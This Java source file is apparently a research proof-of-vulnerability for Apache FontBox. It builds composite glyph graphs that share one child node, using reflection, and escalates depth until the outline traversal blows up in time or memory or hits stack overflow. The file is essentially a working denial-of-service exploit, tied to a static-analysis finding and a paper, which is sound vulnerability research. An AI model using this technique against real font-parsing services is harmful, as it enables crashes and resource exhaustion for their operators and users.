package io.github.ssc_fort.pov.fontbox;

import org.apache.fontbox.ttf.GlyphDescription;

import java.lang.reflect.Constructor;
import java.lang.reflect.Field;
import java.util.ArrayList;
import java.util.HashMap;
import java.util.List;
import java.util.Map;

/**
 * Standalone runner for the fontbox composite-glyph DAG PoV. It escalates the sharing depth,
 * consuming (resolving the outline of) each graph, until one of three failure conditions ends the
 * run: (1) a StackOverflowError, (2) an OutOfMemoryError -- NOT caught, they crash the JVM; or
 * (3) the {@link #TIMEOUT_MILLIS} deadline -- a watchdog prints "timeout reached" and stops.
 *
 * <p><b>Derived from the TTT analysis output alone</b>, with no TTF format knowledge and no input
 * file. The finding used, verbatim:
 * <pre>
 *   Composite [cont=GlyfCompositeDescript, comp=GlyphDescription, field=descriptions, kind=COLLECTION]
 *   Traversal [GlyfCompositeDescript.getXCoordinate(int) / getFlags(int) / getPointCount() ...]
 *   Trigger   [reachable from getPath (depth 5)]
 * </pre>
 * The container is a subtype of the component it holds, so a many-to-many graph is constructible:
 * give every parent the SAME child instance. That is the SerialDoS construction (Listing 1.1) with
 * the types the analysis named substituted in. The "input" here is the object graph rather than a
 * file, so the size column reports nodes; the graph is linear in depth while the traversal is
 * exponential, which is the amplification the paper characterises.
 *
 * Run: mvn -q compile exec:java
 */
public final class Main {

    /** Hard wall-clock timeout for the whole run. */
    public static final long TIMEOUT_MILLIS = 60_000; // one minute

    /** Components per composite node -- the sharing fan-out; path count is FANOUT^depth. */
    static final int FANOUT = 5;

    private Main() {}

    public static void main(String[] args) {
        Thread watchdog = new Thread(() -> {
            try {
                Thread.sleep(TIMEOUT_MILLIS);
            } catch (InterruptedException e) {
                return;
            }
            System.out.println("timeout reached");
            System.out.flush();
            Runtime.getRuntime().halt(3);      // stop the program immediately
        }, "timeout");
        watchdog.setDaemon(true);
        watchdog.start();

        // Escalate from the smallest graph. SOF/OOM are Errors -> not caught -> crash.
        for (int depth = 1; ; depth++) {
            long beforeGeneration = System.nanoTime();
            GlyphDescription input = generate(depth);
            long afterGeneration = System.nanoTime();
            long beforeConsumption = afterGeneration;
            try {
                consume(input);
                long afterConsumption = System.nanoTime();
                System.out.printf("input at level %,d is %,d nodes, generated in %,dms and consumed in %,dms%n",
                        depth, depth + 1,
                        (afterGeneration - beforeGeneration) / 1_000_000,
                        (afterConsumption - beforeConsumption) / 1_000_000);
            } catch (Exception e) {
                // a benign per-depth exception is not one of the three failure conditions; keep going
            }
        }
    }

    /** Generate a potentially vulnerable input at a given depth: a shared-node composite DAG. */
    static GlyphDescription generate(int depth) {
        try {
            GlyphDescription cur = new Leaf();
            for (int k = 0; k < depth; k++) cur = node(FANOUT, k + 1, cur);
            return cur;
        } catch (Exception e) {
            throw new RuntimeException(e);
        }
    }

    /** Consume the input: what GlyphData.getPath() does -- walk every point of the outline. */
    static void consume(GlyphDescription root) {
        root.resolve();
        int points = root.getPointCount();
        long sink = 0;
        for (int i = 0; i < points; i++) sink += root.getXCoordinate(i);
        if (sink == Long.MIN_VALUE) System.out.print("");   // keep the loop live
    }

    // ---- graph construction (uses only types named by the analysis) ----

    /** One composite node whose FANOUT components all name the same child -> N-way sharing. */
    static GlyphDescription node(int fanout, int childIndex, GlyphDescription child) throws Exception {
        Object d = alloc("org.apache.fontbox.ttf.GlyfCompositeDescript");
        List<Object> components = new ArrayList<>();
        for (int i = 0; i < fanout; i++) {
            Object c = alloc("org.apache.fontbox.ttf.GlyfCompositeComp");
            set(c, "glyphIndex", childIndex);
            components.add(c);
        }
        Map<Integer, GlyphDescription> descriptions = new HashMap<>();
        descriptions.put(childIndex, child);           // the shared node

        set(d, "components", components);
        set(d, "descriptions", descriptions);
        set(d, "resolved", false);
        set(d, "beingResolved", false);
        // Lazily-computed caches use -1 as "not yet computed"; reflective allocation zeroes them.
        for (String cache : new String[]{"pointCount", "contourCount"}) {
            try { set(d, cache, -1); } catch (NoSuchFieldException ignored) { }
        }
        return (GlyphDescription) d;
    }

    /** Allocate without invoking the package-private, stream-reading constructor. */
    static Object alloc(String className) throws Exception {
        Class<?> c = Class.forName(className);
        Constructor<Object> objCtor = Object.class.getDeclaredConstructor();
        return sun.reflect.ReflectionFactory.getReflectionFactory()
                .newConstructorForSerialization(c, objCtor).newInstance();
    }

    static void set(Object target, String field, Object value) throws Exception {
        Field f = target.getClass().getDeclaredField(field);
        f.setAccessible(true);
        f.set(target, value);
    }

    /** Leaf component: the analysis says the composite holds GlyphDescription, a public interface. */
    static final class Leaf implements GlyphDescription {
        public int getEndPtOfContours(int i) { return 0; }
        public byte getFlags(int i)          { return 1; }
        public short getXCoordinate(int i)   { return 0; }
        public short getYCoordinate(int i)   { return 0; }
        public boolean isComposite()         { return false; }
        public int getPointCount()           { return 1; }
        public int getContourCount()         { return 1; }
        public void resolve()                { }
    }
}
